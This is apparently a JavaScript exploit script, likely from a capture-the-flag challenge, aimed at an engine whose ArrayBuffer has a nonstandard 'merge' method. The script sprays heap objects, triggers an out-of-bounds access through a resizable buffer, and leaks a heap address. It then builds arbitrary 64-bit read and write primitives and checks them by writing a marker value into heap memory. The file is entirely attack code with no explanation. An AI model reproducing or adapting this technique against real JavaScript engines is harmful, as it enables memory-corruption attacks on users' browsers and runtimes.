let bin = [];
function makeObjs(n)
{
  for (let i = 0; i < n; i++)
  {
    a = {};
    a['a' + i] = 0x1337;
    bin.push(a);
  }
}

function hex(num)
{
  return '0x' + num.toString(16);
}

makeObjs(0x20-14-1-1-1-1-1-1-1-1-1-1);

let vulnAB = new ArrayBuffer(0x03, { maxByteLength: 0x06 });
let oobAB  = new ArrayBuffer(0x08);
let aarwAB = new ArrayBuffer(0x08);

let vuln = new Uint8Array(vulnAB);
let tmp  = new Uint8Array(oobAB);
tmp.set([0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
vulnAB.merge(vulnAB);
oobAB.resize(0x100);
let oob = new BigUint64Array(oobAB);

let leak = oob[5];
let heap = leak & ~0xFFFFFn;

function aar64(address)
{
  oob[5] = address;
  aarw   = new BigUint64Array(aarwAB);
  return aarw[0];
}

function aaw64(address, value)
{
  oob[5]  = address;
  aarw    = new BigUint64Array(aarwAB);
  aarw[0] = value;
}

console.log(hex(leak))
console.log(hex(heap))
console.log(hex(aar64(heap+0x37028n)))
aaw64(heap+0x37028n, 0x1337133713371337n)
console.log(hex(aar64(heap+0x37028n)))
